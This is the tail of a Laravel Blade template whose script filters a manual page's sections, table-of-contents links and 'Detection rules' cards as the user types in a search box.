    search?.addEventListener('input', () => {
        const q = search.value.trim().toLowerCase();
        let shown = 0;
        sections.forEach((section) => {
            const match = q === '' || section.textContent.toLowerCase().includes(q);
            const headingHit = section.querySelector('h2').textContent.toLowerCase().includes(q);
            // Inside "Detection rules", show only the matching rule cards.
            section.querySelectorAll('.lf-manual-rule').forEach((card) => {
                card.classList.toggle('d-none', q !== '' && ! headingHit && ! card.textContent.toLowerCase().includes(q));
            });
            section.classList.toggle('d-none', ! match);
            links.find((a) => a.dataset.toc === section.id)?.classList.toggle('d-none', ! match);
            if (match) { shown++; }
        });
        empty.classList.toggle('d-none', shown > 0);
    });
});
</script>
@endsection
